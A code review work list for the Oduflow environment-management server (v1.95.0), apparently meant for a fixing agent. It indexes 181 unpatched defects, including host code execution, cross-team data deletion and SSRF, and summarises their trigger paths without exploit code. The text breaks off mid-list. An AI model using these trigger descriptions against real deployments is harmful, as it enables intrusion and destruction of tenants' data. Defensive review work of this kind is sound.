# Oduflow code review — v1.95.0

| | |
|---|---|
| Reviewed commit | `d61d4c5` (Release v1.95.0), branch `litnimax/review` |
| Review date | 2026-12-04 |
| Status | **Complete.** 181 open issues: 7 P0, 35 P1, 94 P2, 45 P3 |
| Method | Read-only review: 19 reviewers, one per subsystem, each reading its slice in full (exceptions are listed in the coverage table); the lead re-read the cited code for every P0 and most P1 entries (the index shows each entry's status) |

This file is a work list for a fixing agent. Nothing in the repository was
changed by the review except the addition of this file.

## How to use this list

Each issue has a stable ID with an area prefix (`SRV-03`, `BAK-01`, ...; the
prefixes are explained under "Scope, method and coverage"). IDs are never
renumbered, so gaps are normal (`SRV-12` and `PRIOR-14` are unused). The
"Index by priority" below lists every issue; the detailed entries follow,
grouped by subsystem in the order the reviewers reported, not by priority.
Find an entry by searching for its ID.

**Handle this file as sensitive.** It describes how to trigger unpatched
defects, including host code execution and deletion of another team's data.
It is untracked. Until the P0 and P1 entries are closed, do not commit it to
a repository that others can read, do not paste entries into commit messages
or pull-request descriptions, and do not build an image from a working tree
that contains it (`Dockerfile` copies the whole tree, see INFRA-01). When
committing fixes, stage files by name.

Work in this order: the P0 entries first, then the port of the unmerged
v1.89.0 patch, then P1 downwards. The Summary gives the reasons. Line
numbers refer to commit `d61d4c5`; re-locate the code by the quoted evidence
if the file has moved on.

Read the whole entry before changing code. Many entries carry an
**Addendum** from a second reviewer, placed either directly under the heading
or after the fix: it usually adds trigger paths or more sites of the same
defect, and sometimes changes the priority (the heading always shows the
current one).

Every issue carries a **verification status**:

- **Verified** — the lead reviewer re-read the code path at `d61d4c5` and
  confirmed the defect.
- **Reported** — found by one reviewer who read the full path; not
  independently re-read. Confirm the trigger before changing code.
- **Needs confirmation** — plausible but the trigger was not fully traced, or
  it depends on runtime behaviour that the review could not observe (live
  Docker, PostgreSQL, cron).

Rules from `AGENTS.md` that apply to every fix:

- **Plan first.** Explain the change and get explicit approval before editing
  code.
- **Dashboard assets.** A change to `templates/static/chat.js` or
  `templates/static/acp-client.js` requires incrementing `CHAT_V` in
  `templates/dashboard.html`. Dashboard and admin UI changes must follow
  `PRODUCT.md` and `DESIGN.md`. AGENTS.md says the `:root` tokens of
  `admin.html` must stay identical to the dashboard's. What exists, and what
  `tests/test_admin_ui.py:415-419` enforces, is one-directional: `admin.html`
  carries every dashboard token with the same value, plus three terminal
  tokens of its own. Keep the dashboard tokens in sync and leave those three
  in place.
- **Coder image.** A change under `docker/agent/` requires bumping
  `ARG CODER_VERSION` in `docker/agent/Dockerfile` and `DEFAULT_AGENT_IMAGE` in
  `src/oduflow/settings.py` to the same tag. Never push the image by hand.
- **Decision records.** A fix that changes an architectural decision updates
  the matching record in `specs/`; a new capability gets a new record.
- **Checks.** `ruff check src/oduflow tests`, `ruff format --check`,
  `mypy src/oduflow` and `pytest` must stay green. The first three are clean
  at `d61d4c5`; `pytest` has eight platform-dependent failures outside the CI
  platform (see "Baseline" and TEST-01), so compare against that baseline
  when working on macOS.
- **Tests that pin the old behaviour.** Some defects are asserted by existing
  tests. Where an issue says so, update those tests as part of the fix.

## Priority definitions

| Priority | Meaning |
|---|---|
| **P0** | Data loss or corruption, an authentication or tenant-isolation break, host code execution by an untrusted party, or a production outage. |
| **P1** | Wrong behaviour with real impact on a common or important path; a security weakness that needs a precondition; a leak that accumulates. |
| **P2** | A bug on an edge path, a robustness gap, a misleading result or status. |
| **P3** | Hygiene with a concrete maintenance or operational cost. |

## Summary

The seven P0 issues, in the order suggested for fixing:

1. **SRV-01** — a dev-environment name such as `prod/erp` folds onto a
   production's container and workspace; `create_environment` and
   `delete_environment` then destroy production data. The guard tests the raw
   name. A small fix; WEB-06 is the same gap on the dashboard routes.
2. **GIT-01** — extra-repo names reach `os.path.join` and `shutil.rmtree`
   unvalidated: a team user can delete an arbitrary host directory and mount
   another team's repository. A small fix (validate at every entry).
3. **WEB-01** — the dashboard create-environment route passes an unvalidated
   `repo_url` to `git clone` (the MCP tool validates it). A small fix.
4. **ENV-01** — Oduflow runs `git` on the host inside a clone whose `.git`
   the tenant can write: host code execution. Needs design work.
5. **ENV-02** — the host reads tenant repository files through symlinks and
   returns or executes the content. Same area as ENV-01.
6. **BAK-01** — backup prune deletes the filestore revision of every snapshot
   whose manifest it failed to read: one transient S3 error loses filestore
   backups.
7. **DOCK-01** — `traefik.*` labels baked into a tenant-chosen image let a
   container claim any hostname, including another team's production. The
   Oduflow side is verified; confirm the Docker and Traefik behaviour with
   one test before fixing.

After the P0 entries and before the wider P1 and P2 work, port the unmerged
v1.89.0 patch (see "Known from the v1.89.0 review"). It touches 46 files and
addresses 13 of the 14 findings of that review that are still open (three
of them only partially), plus five more defects; later fixes in the same
files would conflict with it. The patch was never run against `d61d4c5`, so
port it as a change of its own and run the checks. Whether to port it as a
whole is the first row of "Decisions for the owner".

For the P1 and P2 work, the section "Issues that share a root cause" shows
where one change closes several entries. The cheapest wide fix is SRV-08
(validate team ids when the configuration is loaded), which removes the
cross-team name collisions behind eight separate sinks.

## Index by priority

Status is the leading word of the entry's verification status; the entry
itself says what exactly was verified. Entries of sections that declare one
status for the whole section inherit it.

<!-- INDEX:BEGIN -->
### P0 — 7 issues

| ID | Status | Issue |
|---|---|---|
| SRV-01 | Verified | `create_environment` with a branch named `prod/<name>` deletes a production's kept workspace |
| ENV-01 | Verified | The tenant-writable `.git` of the managed clone gives host code execution through host-side git |
| ENV-02 | Verified | The host reads tenant repository files through symlinks and hands the contents to the tenant |
| BAK-01 | Verified | Prune deletes the filestore revision of every snapshot whose manifest it failed to read or cache |
| GIT-01 | Verified | Extra-repo names are never validated on the delete, fetch and checkout paths: a team user can delete an arbitrary host directory and mount another team's repository |
| DOCK-01 | Needs confirmation | `traefik.*` labels baked into a tenant-chosen image let a container claim any hostname behind Traefik |
| WEB-01 | Verified | Dashboard create-environment passes an unvalidated `repo_url` to `git clone` |

### P1 — 35 issues

| ID | Status | Issue |
|---|---|---|
| PRIOR-01 | Reported | A revoked environment token is re-adopted from a legacy container label |
| PRIOR-02 | Reported | `recreate_environment` destroys the environment's agent identity and data |
| INFRA-01 | Verified | A manual image build ships private working-tree files into the public image |
| SRV-02 | Verified | Lock keys are forgeable and not team-scoped: one team can block another team's operations |
| SRV-03 | Verified | `http_request_to_odoo` follows redirects: SSRF from the server process, available to scoped tokens |
| SRV-04 | Verified | `read_output` does not check team or environment for development outputs; ids are 32-bit |
| SRV-05 | Verified | Tenant-controlled container output is read into server memory without a bound |
| SRV-06 | Verified | `attach_filestore` over HTTP runs `rsync -a` from a caller-chosen remote as root, with no timeout |
| SRV-08 | Verified | Team ids are unvalidated, so resource names are ambiguous across teams; one team can destroy or read another team's data |
| SRV-09 | Reported | All tools share AnyIO's default 40-thread limiter; lock-free calls with no overall timeout can stall the whole server |
| SRV-13 | Verified | `privileged`, `host_mode` and raw external volumes are available to every team credential with no operator gate |
| ENV-03 | Needs confirmation | Environment database names over 63 bytes are truncated by PostgreSQL; creating one environment drops another's database |
| SYS-01 | Verified | Publishing an environment under a new template name re-parents it onto that template while its label still names the old one |
| SYS-02 | Verified | Nested template names: a phantom parent template is listed, and deleting it removes every child template's files |
| SYS-03 | Verified | HTTP template import follows redirects past the SSRF guard and returns the response body to the caller |
| SYS-04 | Reported | A failed template load leaves a partial database under the template's name, and environment creation will clone it |
| BAK-02 | Verified | The filestore backup silently omits unreadable directories and reports a complete snapshot |
| BAK-03 | Needs confirmation | A targeted PITR leaves `recovery_target_time` behind; a later no-target restore inherits it |
| BAK-04 | Reported | Failed or stalled scheduled backups are not flagged anywhere an operator looks |
| ENV-10 | Verified | `update_environment` checks public-hostname availability only after the container is removed and the rename is applied |
| ENV-11 | Verified | A new environment created under a renamed environment's old name takes over its PostgreSQL role |
| DOCK-02 | Verified | Port mode: a service may publish any host port, including one inside another team's range |
| PROD-01 | Verified | `reconfigure_production` removes the old container before the new image is known to be runnable |
| PROD-02 | Verified | A failed `git fetch` during a deploy restarts a healthy production and records a rollback |
| PROD-03 | Verified | `reconfigure_production` replaces extra-addon worktrees in place under the running container |
| WEB-02 | Verified | The Agent Chat relay parks threads of the event loop's default executor; a handful of open chats deadlocks Agent Chat, attachments and agent-session start-up for every team |
| WEB-03 | Verified | Unauthenticated endpoints read an unbounded request body into memory |
| WEB-04 | Verified | A scoped share session can read other containers' logs through the `container` query parameter |
| WEB-05 | Verified | Port routing mode sends the dashboard session cookie to every environment's Odoo |
| STK-01 | Verified | Stack apply plans "create" for an environment whose container is missing, and the create destroys its database and workspace |
| STK-02 | Verified | The Stack service plan never converges for images that declare `VOLUME`; services without `hostname` are destroyed and recreated on every apply |
| SYS-15 | Needs confirmation | `template1` and `postgres` stay open to every tenant role: one idle session blocks all default-template `CREATE DATABASE` |
| SYS-16 | Verified | `_run_restore_client` has no deadline and loads the whole container log into memory, with no log size cap |
| SYS-17 | Needs confirmation | Tenant database roles have no connection limit while the shared clusters have a fixed `max_connections` |
| ADM-01 | Verified | The Agent Chat sanitizer keeps `id`, `name`, `for` and form controls, so agent output can shadow dashboard form fields |

### P2 — 94 issues

| ID | Status | Issue |
|---|---|---|
| PRIOR-03 | Reported | One corrupt pin file turns every template sync into a recorded failure |
| PRIOR-04 | Reported | `refresh_environment` cleanup masks the real error or fails a committed refresh |
| PRIOR-05 | Reported | A cron file that cron will ignore is reported as installed |
| PRIOR-06 | Reported | `rename_env` drops a displaced agent uid without queuing its cleanup |
| PRIOR-07 | Reported | Template import holds the exclusive team lock for the whole download |
| PRIOR-08 | Reported | After a cluster PITR, productions restart one at a time behind health waits |
| PRIOR-09 | Reported | Template re-sync orphans or skips newly entered S3 credentials |
| PRIOR-10 | Reported | The template-sync status probe contends the real template lock |
| PRIOR-11 | Reported | A filestore file changing type mid-scan aborts the whole production backup |
| PRIOR-12 | Reported | Production `odoo.conf` (may hold `admin_passwd`) is briefly world-readable |
| PRIOR-15 | Reported | The coder entrypoint reinstalls Claude Code `@latest` in place under live sessions |
| UI-01 | Reported | Production Settings "Apply" re-sends every field from a stale form and reverts concurrent changes |
| UI-02 | Reported | Bulk selection can include an environment the operator did not pick, and the confirm dialog names only five |
| UI-03 | Reported | `escAttr` is used for plain HTML attribute values and corrupts `'` and `\` |
| UI-04 | Reported | A late response overwrites a modal that now shows a different target |
| INFRA-02 | Reported | Git credential changes never reach the agent container |
| INFRA-03 | Verified | `clone-env.sh` refresh moves the branch to origin and drops unpushed commits |
| INFRA-04 | Reported | `clone-env.sh` overwrites generated config instead of merging, and its warning is never shown |
| INFRA-05 | Verified | `get_agent_instructions` on a scoped endpoint reveals other environments and prescribes denied tools |
| INFRA-06 | Verified | The agent guide names `protect_environment`, which is not an MCP tool |
| INFRA-07 | Reported | Runtime imports depend on undeclared, unbounded transitive dependencies; no lockfile |
| SRV-07 | Reported | `_resolve_team` falls back to the Host header when a verified token maps to no team |
| SRV-10 | Reported | The reaper acts on a stale snapshot and can delete an environment that was just started |
| SRV-11 | Reported | Strict UTF-8 decoding turns a completed command into "invalid input" and skips the post-install restart |
| SRV-14 | Reported | Concurrent service operations of one team lose each other's presets |
| SRV-15 | Reported | `run_service_command` has no execution bound |
| SRV-16 | Reported | Service and volume tool output is read whole and decoded strictly |
| SRV-17 | Reported | `create_production` and `reconfigure_production` run any image already present in the shared Docker daemon |
| SRV-18 | Reported | `--log-level warning\|error` starves the startup watchdog, which then kills a slow but healthy start |
| SRV-19 | Verified | `oduflow cleanup --dry-run --force` deletes |
| ENV-04 | Reported | Failures between workspace creation and container start are not rolled back |
| ENV-05 | Reported | A template without a `filestore/` directory yields an environment with no filestore mount |
| ENV-06 | Reported | The pre-create cleanup runs before the request's own refusals |
| SYS-05 | Reported | Publish: files the source environment writes between the snapshot and its stop are deleted |
| SYS-06 | Reported | Publish reports success without a filestore when the source mount is stale |
| SYS-07 | Reported | A template filestore is deleted before its replacement is in place |
| SYS-08 | Reported | `list_templates` recreates the `metadata.json` that marks a failed re-publish as not ready |
| SYS-09 | Reported | Production workloads are not started after a failed enable, and are started unintentionally whenever production PostgreSQL was found stopped |
| SYS-10 | Reported | `destroy_system` removes kept databases of soft-deleted productions and all service databases |
| SYS-11 | Reported | `init_template --force` deletes the existing dump and filestore before the build can fail |
| SYS-12 | Reported | Tenant bridges get an unconditional `INPUT ... ACCEPT` rule on the host |
| SYS-13 | Reported | `cleanup_orphans` honours `.protected` only for the workspace directory |
| BAK-05 | Needs confirmation | After a PITR no base backup is requested, and base selection ignores timelines |
| BAK-06 | Reported | Chunk fossils are never deleted once any production stops producing revisions |
| BAK-07 | Reported | Pre-deploy snapshots run without the team's backup-store lock |
| BAK-08 | Reported | Failed snapshots leave full database dumps in S3 that nothing reclaims |
| BAK-09 | Reported | A failing `delete retain` makes the scheduler take up to three base backups a day |
| BAK-10 | Reported | `restore_production` uses an unvalidated `snapshot_id` as a filesystem path |
| BAK-11 | Reported | Snapshot restore stages the filestore without a free-space check |
| BAK-12 | Reported | Cluster PITR reports every stopped production as restarted |
| BAK-13 | Reported | WAL recovery gives PostgreSQL 30 seconds, then the next monitor tick stops it again |
| BAK-14 | Reported | The PITR base-backup fetch is capped at 30 minutes and the helper is killed mid-fetch |
| ENV-12 | Reported | `recreate_environment` destroys the environment before it knows the replacement can be built |
| ENV-13 | Reported | `recreate_environment` does not replay stack labels, auto-install modules or the stack sanitize setting |
| ENV-14 | Reported | `pull_environment` consumes the git diff before steps that can raise, so the next pull reports "Already up to date" with nothing applied |
| ENV-15 | Reported | `switch_branch` validates the `extra_addons` override only in its last step |
| ENV-16 | Reported | `update_environment` swallows a failed filestore-overlay remount and starts Odoo on the raw directory; `restart_environment` has no overlay check |
| GIT-02 | Reported | The `[backup]` S3 credentials are lent to every team for any prefix of the backup bucket |
| GIT-03 | Reported | A leftover `previous-filestore` in the staging directory makes every later template sync fail after it has already reloaded the database |
| GIT-04 | Reported | Production extra-addons worktrees resolve a bare branch name, so a same-named tag wins over the branch |
| GIT-05 | Reported | `git diff --name-only` output is parsed without `-z`, so changes to files with non-ASCII names are ignored |
| DOCK-03 | Reported | Service and helper containers run without memory or pids limits |
| DOCK-04 | Reported | `update_service` leaves the service deleted when validation fails after the old container is removed |
| DOCK-05 | Reported | `run_odoo_tests` validates the normalised module list but passes the raw string to Odoo |
| PROD-04 | Verified | `delete_production(drop_database=True)` deletes the workspace and the record when the DROP fails, and reports the database as dropped |
| PROD-05 | Reported | `reconfigure_production(repo_url=... / git_user=...)`: a failed clone leaves the record on the new repository and a retry is a no-op |
| PROD-06 | Reported | A deploy starts a production that was taken offline with `stop_production` |
| WEB-06 | Verified | Dashboard dev-environment routes have no production guard |
| WEB-07 | Reported | All PTY terminals share one 128-thread pool with no per-team or per-session cap |
| WEB-08 | Verified | Destructive production flags are parsed with `bool(...)`, so the JSON string `"false"` means true |
| WEB-09 | Reported | Log endpoints read an unbounded number of lines into memory |
| AUTH-01 | Verified | A minted OAuth token of team `x` resolves to team `team_x` when both exist |
| AUTH-02 | Verified | The login throttle is reset by any successful share-link exchange or any team's login |
| AUTH-03 | Reported | Unauthenticated `/authorize` requests accumulate authorization codes without bound |
| AUTH-04 | Reported | `submit_agent_feedback` runs a quadratic regex over unbounded input while holding the GIL |
| CFG-01 | Reported | Deleting an environment under an alias spelling (`feature-x` for `feature/x`) leaves its slot, port, share link and scoped token behind |
| CFG-02 | Reported | Hostnames under another team's dashboard hostname are not reserved in the legacy (no `base_domain`) layout |
| CFG-03 | Reported | Migration 0002 can leave a database with connections disabled, and the re-run skips it |
| STK-03 | Reported | A protected Stack service is not preflighted: apply aborts half-way, and with `--stack` the server cannot start |
| STK-04 | Reported | `/healthz` (unauthenticated): the cache TTL is measured from the start of the computation, with no single-flight and no timeouts |
| STK-05 | Reported | `self-update` reports "Package upgraded" and "now running vX" without verifying either |
| SYS-18 | Verified | `get_team_db_usage_bytes` skips every loaded template database, so `db_quota_gb` and usage reporting under-count |
| SYS-19 | Reported | `_exec_sql` returns stdout and stderr merged, while callers compare the result exactly |
| ADM-02 | Reported | The same sanitizer keeps `style`, `class` and remote media: agent text can overlay the UI and make the operator's browser fetch attacker URLs |
| ADM-03 | Reported | Stop reports the turn finished before the agent confirms, and leaves the permission prompt live |
| ADM-04 | Reported | Send is not gated on chat status: a prompt can go to the conversation just left, or be consumed after a disconnect |
| ADM-05 | Reported | Server settings console: a failed request leaves cluster restore, Save and Validate stuck with no message |
| ADM-06 | Reported | Server settings console: saving a form change or a revert silently discards unsaved Raw TOML edits |
| ADM-07 | Reported | Connect link busy page: clicking "Try again" while the retry timer is pending burns the one-time link |
| ADM-08 | Reported | `/admin` can be framed by same-site environment hosts (no anti-framing header) |
| PRIOR-U1 | Reported | Predictable temp name in the private atomic writers |
| PRIOR-U2 | Reported | `secrets.json` has no cross-process lock |
| PRIOR-U3 | Reported | A raw S3 key silently overwrites an existing secret named `s3-template-<name>` |
| PRIOR-U4 | Reported | The chunkstore reads through a symlink or blocks on a FIFO swapped in after the scan |

### P3 — 45 issues

| ID | Status | Issue |
|---|---|---|
| PRIOR-13 | Reported | The Odoo filestore mount path is a literal repeated at five sites |
| UI-05 | Reported | A failed asset load is cached forever |
| UI-06 | Reported | "Refresh from S3" ignores a failed refresh and re-shows the cached snapshot list |
| INFRA-08 | Reported | CI can publish from unmerged refs and runs third-party actions on mutable refs |
| INFRA-09 | Reported | CI tests a different interpreter and dependency set than the shipped artifacts |
| INFRA-10 | Reported | Coder image build inputs are unpinned despite the immutable-image contract |
| INFRA-11 | Reported | Root helpers in the coder image resolve commands through an agent-writable PATH entry |
| INFRA-12 | Reported | `AGENTS.md` instructions that do not match the repository |
| INFRA-13 | Needs confirmation | The Odoo 19 guide omits changes that the Odoo 20 guide attributes to 19 |
| INFRA-14 | Reported | Tracked files that do not belong in the repository |
| TEST-01 | Verified | Eight unit tests fail outside the CI platform (macOS, Python 3.14) |
| SRV-20 | Reported | `list_productions` returns the raw output tail of each production's last failed deploy |
| ENV-07 | Reported | Rollback drops the role before the database, so the role always survives |
| ENV-08 | Reported | `remount_template_overlays` swallows a failed container restart |
| ENV-09 | Reported | A failed apt or pip dependency install is reported as a successful create |
| SYS-14 | Reported | `init_template` uses one fixed build database and container name for all teams and templates |
| BAK-15 | Reported | A committed restore is reported as failed if the final `DROP DATABASE` errors |
| BAK-16 | Reported | The public `/healthz` returns the raw S3 client error |
| BAK-17 | Reported | PITR leftovers and PostgreSQL logs accumulate inside the data volume |
| BAK-18 | Needs confirmation | `S3Storage.exists` treats HTTP 403 as "absent", so `ensure_config` can mint new store keys |
| ENV-17 | Reported | The rename failure message says the data is under the old name when it has already moved |
| GIT-06 | Reported | `git_user` is spliced into the URL authority after the host was validated |
| GIT-07 | Reported | Inline HTTPS credentials of an extra repo stay in the bare repo config and on the git command line |
| GIT-08 | Reported | `setup_repo_auth` stores percent-encoded credentials undecoded and always under `protocol=https` |
| GIT-09 | Reported | The maintenance container of `refresh_environment` carries no managed or team label and leaks if the server dies mid-refresh |
| DOCK-06 | Reported | The log level filter is case-sensitive on the caller's side and silently returns nothing |
| DOCK-07 | Reported | `search_in_odoo` passes the pattern to grep without `--` |
| PROD-07 | Reported | The purge sweep clears tombstones from a stale registry snapshot without taking the production lock |
| WEB-10 | Reported | `ws_terminal` and `ws_sql_terminal` echo raw exception text to the browser, including scoped share visitors |
| AUTH-05 | Reported | Refresh-token records are never pruned |
| AUTH-06 | Reported | Import tokens are stored world-readable, with the token as the file name |
| CFG-04 | Reported | Migration 0001 renames an already-migrated container again when the team id equals the branch name or starts with `<branch>-` |
| STK-06 | Reported | Credentials in `extraRepositories.<name>.repoUrl` are printed in the plan and logged at startup |
| STK-07 | Reported | `apply_stack` mutates services, volumes and service databases without the resource keys every other caller takes |
| STK-08 | Reported | Activity is recorded under the name the caller typed, while the reaper reads the container label |
| STK-09 | Reported | A non-UTF-8 file in a Stack-managed volume path crashes `stack plan` / `apply` / `status` |
| SYS-20 | Reported | A server crash or restart during a load leaves the restore client container and a loader role with a valid password behind |
| SYS-21 | Reported | Recreating Traefik on configuration drift leaves it detached from every team network until PostgreSQL has been ensured and is ready |
| ADM-09 | Reported | Server settings console: a revealed secret stays cached after a Raw TOML save or a revert |
| ADM-10 | Reported | Closing a chat before `/info` returns leaves an unowned WebSocket and adapter running |
| ADM-11 | Reported | A failed model switch is swallowed and the selector shows a model the session is not using |
| ADM-12 | Reported | Remove on a pending attachment is hard to click while it uploads |
| ADM-13 | Reported | Enter during IME composition sends the prompt |
| ADM-14 | Reported | `login.html` departs from two normative DESIGN.md rules |
| PRIOR-U5 | Reported | Region and credential metadata are dropped on a re-sync of an unchanged archive |
<!-- INDEX:END -->

## Issues that share a root cause

A navigation aid written by the lead reviewer. Each entry stands on its own;
the groups show where one helper or one decision serves several entries.

| Root cause | Entries | One fix |
|---|---|---|
| The production namespace is tested on the raw name, and create paths clean up "leftovers" before they refuse | SRV-01, WEB-06, ENV-06, STK-01 | One guard on the folded name in the ops layer; no cleanup before all refusals; an explicit `allow_cleanup` switch |
| Identifiers are not validated at one choke point, so derived names collide, truncate or traverse | SRV-08, ENV-03, ENV-11, AUTH-01, CFG-01, CFG-04, GIT-01, SYS-02, SYS-14, BAK-10, STK-08 | Validate team ids, environment names, template names, repo names and snapshot ids where they enter; derive every resource name through one injective helper |
| The host runs git or reads files inside trees a tenant controls | ENV-01, ENV-02, WEB-01, SRV-06, PRIOR-U4 | Run git inside a container or against a server-owned `.git`; open tenant files with `O_NOFOLLOW` under a resolved root; validate URLs at the ops layer |
| `urllib` follows redirects past the SSRF guard | SRV-03, SYS-03 | One opener that refuses or re-validates redirects, with a body cap and a total deadline |
| Output, logs and request bodies are read whole and decoded strictly; calls have no deadline | SRV-05, SRV-11, SRV-15, SRV-16, SYS-16, WEB-03, WEB-09, STK-09, AUTH-03, AUTH-04, DOCK-03 | One bounded stream reader with `errors="replace"`; a deadline on every exec, wait and HTTP call |
| Shared thread pools can be exhausted by blocked calls | SRV-09, WEB-02, WEB-07, STK-04 | Dedicated bounded pools per kind of work; timeouts; single-flight for `/healthz` |
| Lock keys are forgeable, not team-scoped, or not taken | SRV-02, SRV-10, SRV-14, STK-07, BAK-07, PROD-07, PRIOR-07, PRIOR-10, PRIOR-U2 | Build every key in `locking.py` as `kind:team:name`; reject `:` in names; take the documented key on every path |
| The old thing is removed before the replacement is known to be good | SYS-04, SYS-07, SYS-11, PROD-01, PROD-03, ENV-10, ENV-12, DOCK-04, STK-02, GIT-03, SYS-21 | Validate and build first, swap last, keep the old one until the new one runs |
| Success is reported for work that did not happen | BAK-02, BAK-04, BAK-12, BAK-15, PROD-04, SYS-06, SYS-19, ENV-08, ENV-09, ENV-14, ENV-16, PRIOR-05, STK-05, SRV-19, UI-06, ADM-03 | Let failures propagate to the result; no broad `except` that downgrades to a warning on a destructive or reporting path |
| Tenants share a PostgreSQL cluster without per-role limits | SYS-15, SYS-17, SYS-18, ENV-03, ENV-11, CFG-03 | `TEMPLATE template0`, `REVOKE CONNECT`, `CONNECTION LIMIT`, names within 63 bytes |
| The network edge trusts what a tenant container presents | DOCK-01, DOCK-02, SYS-12, WEB-05, CFG-02, ADM-08, SRV-07 | Constrain Traefik to Oduflow-issued labels; validate published ports and hostnames per team; anti-framing headers |
| Agent output and API errors are rendered or returned with too little filtering | ADM-01, ADM-02, UI-03, BAK-16, SRV-20, WEB-10, STK-06, GIT-07 | An allow-list sanitizer for chat; fixed public error details |

## Decisions for the owner

These entries cannot be closed by a code change alone.

| Entry | Decision needed |
|---|---|
| PRIOR-01 to PRIOR-15 | Port the unmerged v1.89.0 patch as one change (recommended, after the P0 fixes) or re-apply it finding by finding. It is 46 files, was never committed and never run against `d61d4c5`, and PRIOR-02, PRIOR-09 and PRIOR-15 list side effects to resolve before merging. |
| SRV-13 | `privileged`, `host_mode` and raw external volumes are open to every team credential. Spec 0007 lists them as service features. Decide whether they stay a team capability or move behind an operator setting. One reviewer rated this P0. |
| WEB-05 | In port routing mode (the default) the dashboard cookie is sent to every environment's Odoo. Choose: a separate dashboard hostname, a session the environment cannot replay, or documenting port mode as a single trust level without share links and scoped tokens. |
| GIT-02 | The operator's `[backup]` S3 credentials serve as the fallback for every team's template import and S3 browser. Spec 0069 documents the fallback without considering several teams. |
| INFRA-06 | The agent guide names `protect_environment`, which is not an MCP tool: add the tool or reword the guide. |
| ADM-14 | Confirm that DESIGN.md binds `login.html` (AGENTS.md names only the dashboard and the settings console). |
| PRIOR-02 | The existing patch stops killing running agent sessions during a recreate; decide whether that is wanted. |

Entries with status **Needs confirmation** depend on behaviour of Docker,
PostgreSQL, WAL-G, Traefik or S3 that the review did not execute. Reproduce
them before fixing: DOCK-01, ENV-03, BAK-03, SYS-15, SYS-17 (P0 and P1),
then BAK-05, BAK-18 and INFRA-13. Two Verified entries have one unexecuted
link in the chain: STK-02 (the shape of Docker's `Mounts` entry for an
anonymous volume) and ADM-01 (not run in a browser).

## Scope, method and coverage

**Method.** The source tree was split into 19 slices. Each slice went to a
separate reviewer with the same brief: the threat model below, the list of
behaviour that is by design, and the priority scale. Reviewers read their
slice in order and in full, followed calls into other modules to confirm or
kill each candidate, and read the decision records in `specs/` that cover the
slice. The lead reviewer then re-read the cited code for every P0 and for
most P1 entries (those are marked Verified; PRIOR-01, PRIOR-02, SRV-09,
SYS-04 and BAK-04 rest on the reviewers' reading alone), merged duplicates
(a defect found by several reviewers is one entry, with addenda), and
recorded disagreements inside the entries.

**Threat model.** Treated as possibly hostile: an unauthenticated HTTP
caller; the holder of a per-environment scoped token or share link (must stay
inside that environment); a user or agent of one team (must not touch another
team or the host); the sender of a webhook; content that Oduflow ingests (git
repositories, dumps, archives, images, a remote Odoo or S3 bucket); code
running inside an environment, service or agent container. Treated as
trusted: the server operator. By design, an authenticated team user may run
arbitrary SQL, shell commands and Odoo code inside that team's own
development environments.

**Slices and ID prefixes.** "Full" means every line was read in order.

| Prefix | Slice | Read |
|---|---|---|
| PRIOR | The 15 findings of the v1.89.0 review and the unmerged patch, re-checked against `d61d4c5` | Every finding and the patch |
| UI | `templates/dashboard.html` | HTML and inline script in full; the CSS (lines 145–1509) was scanned mechanically for tokens, URLs and state rules, not read line by line |
| INFRA | `Dockerfile`, `docker/agent/*`, `.github/*`, `pyproject.toml`, requirements files, `mkdocs.yml`, `scripts/`, both `conftest.py`, `templates/agent_guides/*` | Full |
| TEST | The baseline run of the unit suite | See "Baseline" |
| SRV | `server.py` (two reviewers: lines 1–4926 and 4927–9630) | Full |
| ENV | `docker_ops/env_ops.py` (two reviewers: 1–3520 and 3521–7269) | Full |
| SYS | `docker_ops/system_ops.py` (two reviewers: 1–3873 and 3874–7615) | Full |
| BAK | `backup_ops.py`, `backup_scheduler.py`, `walg.py`, `wal_monitor.py`, `s3_client.py`, `chunkstore/*`, the WAL shell templates, `templates/postgresql.conf` | Full |
| GIT | `git_ops.py`, `git_analysis.py`, `extra_addons.py`, `template_import.py`, `template_generations.py`, `template_sync.py`, `bundled_upgrade.py`, `module_versions.py`, `odoo_version.py`, `oca_catalog.py`, `oca_import.py`, `po_tools.py`, `templates/import-odoo.sh` | Full |
| DOCK | `docker_ops/odoo_ops.py`, `odoo_rpc.py`, `service_ops.py`, `service_presets.py`, `service_database_ops.py`, `volume_ops.py`, `volume_file_ops.py`, `build_ops.py`, `image_cleanup.py`, `client.py`, `stats.py`; `image_builds.py`, `cli_build.py`, `service_runtime.py` | Full |
| PROD | `docker_ops/production_ops.py`, `production_mcp.py`, `production_registry.py`, `production_access.py`, `stack_production.py`, `prod_tune.py`, `pg_tune.py`, `pg_hba.py`, `webhooks.py`, `postgres_migration.py`, `templates/odoo-prod.conf` | Full |
| WEB | `web_ui.py` (two reviewers: 1–4000 and 3960–8030), `ui_scope.py`, `ui_totp.py`, `env_share.py` | Full |
| AUTH | `oauth_provider.py`, `oauth_token_store.py`, `scoped_access.py`, `env_tokens.py`, `connect_tokens.py`, `import_tokens.py`, `artifact_tokens.py`, `secret_store.py`, `env_credentials.py`, `service_database_credentials.py`, `licensing.py`, `url_safety.py`, `agent_sessions.py`, `agent_uploads.py`, `agent_uids.py`, `agent_config.py`, `sanitizer.py`, `log_redaction.py`, `mcp_log_filters.py`, `feedback.py`, `agent_feedback.py` | Full |
| CFG | `settings.py`, `config_schema.py`, `config_store.py`, `admin_ui.py`, `branding.py`, `migrations.py`, `locking.py`, `naming.py`, `hostname_registry.py`, `port_registry.py`, `domains.py`, `quotas.py`, `instance_lock.py`, `fsutil.py`, `templates/oduflow.toml`, `templates/odoo.conf` | Full |
| STK | `stack_ops.py`, `stack_models.py`, `stack_loader.py`, `stack_state.py`, the Stack JSON schema, `reaper.py`, `self_update.py`, `updates.py`, `systemd.py`, `prereqs.py`, `startup_watchdog.py`, `health.py`, `client.py`, `activity.py`, `output_cache.py`, `resource_plan.py`, `telemetry.py`, `errors.py`, `models.py` | Full |
| ADM | `templates/admin.html`, `templates/static/chat.js`, `templates/static/acp-client.js`, `templates/login.html`, `templates/connect.html` | Full |

**Not covered.**

- **Nothing was executed** against Docker, PostgreSQL, Traefik, S3, a browser
  or a running Oduflow server. Every statement about their runtime behaviour
  comes from reading code and documentation, and the affected entries say so.
- **The test suite** (222 files, about 98,000 lines) was not reviewed. Tests
  are mentioned only where an entry found one that pins the defect.
- **`docs/` and `specs/`** were read as reference, to tell intended behaviour
  from defects, not reviewed for accuracy. The exceptions are the entries
  that cite them (for example INFRA-06, INFRA-12, INFRA-13).
- **Vendored browser assets** (`marked.min.js`, `xterm.js`, `addon-fit.js`)
  were not read; of `purify.min.js` only the allow-lists and the attribute
  check were read.
- **Open leads** that reviewers named and did not trace:
  - which further dev tools (`run_odoo_shell`, `run_db_query`,
